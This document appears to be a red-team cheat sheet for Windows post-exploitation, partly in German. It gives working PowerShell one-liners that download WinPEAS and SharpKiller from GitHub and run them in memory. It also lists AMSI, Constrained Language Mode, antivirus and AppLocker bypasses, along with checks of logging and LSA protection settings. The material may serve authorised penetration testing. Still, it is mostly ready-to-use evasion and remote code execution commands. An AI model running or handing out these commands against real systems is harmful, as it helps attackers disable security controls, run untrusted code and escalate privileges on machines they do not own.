## Useful Links:

- https://github.com/S3cur3Th1sSh1t/PowerSharpPack/tree/master/PowerSharpBinaries
- https://github.com/LuemmelSec/Client-Checker/blob/main/Client-Checker.ps1
- https://raw.githubusercontent.com/itm4n/PrivescCheck/master/PrivescCheck.ps1
- https://www.ransom-check.de/ransomware-check/ - Test Applocker


## Enumeration
Execute Winpeas
```
$url = "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASany_ofs.exe";$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")
```

## Amsibypasses
Execute SharpKiller
```
$url = "https://github.com/S1lkys/SharpKiller/releases/download/1.1/Sharp-Killer.exe"; $cli = New-Object System.Net.WebClient; $sk=[System.Reflection.Assembly]::Load([byte[]]( $cli.DownloadData($url)));$vars = New-Object System.Collections.Generic.List[System.Object];$BindingFlags= [Reflection.BindingFlags] "NonPublic,Static";$sk.EntryPoint.Invoke($null,@(,$passed));
```
## CLM-Bypasses 
Constrained Language Mode Bypass
```
$CurrTemp = $env:temp
$CurrTmp = $env:tmp
$TEMPBypassPath = "C:\windows\temp"
$TMPBypassPath = "C:\windows\temp"

Set-ItemProperty -Path 'hkcu:\Environment' -Name Tmp -Value "$TEMPBypassPath"
Set-ItemProperty -Path 'hkcu:\Environment' -Name Temp -Value "$TMPBypassPath"

Invoke-WmiMethod -Class win32_process -Name create -ArgumentList "Powershell.exe"
sleep 5

```

CLM-Bypass und AV-Bypass mit psdl.dll und Process Mitigation Policy - MicrosoftSignedOnly
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /U psdl.dll
```
Powershell Logging
```
[ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static').GetValue("")
```
LanguageMode
```
$ExecutionContext.SessionState.LanguageMode 
```

LSA-Schutz PPL und Credentialguard- Flags: RunAsPPL & LsaCfgFlags
```
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa
```


## Applocker + CLM + AV Bypass through MSIX Package
1. Copy MSIX-Applocker-Bypass_1.0.20.0_x64_Debug.msix to writable folder
2. Start a new CMD terminal
3. Install package
4. It should attach to the CMD Terminal and spwan a new PowerShell terminal
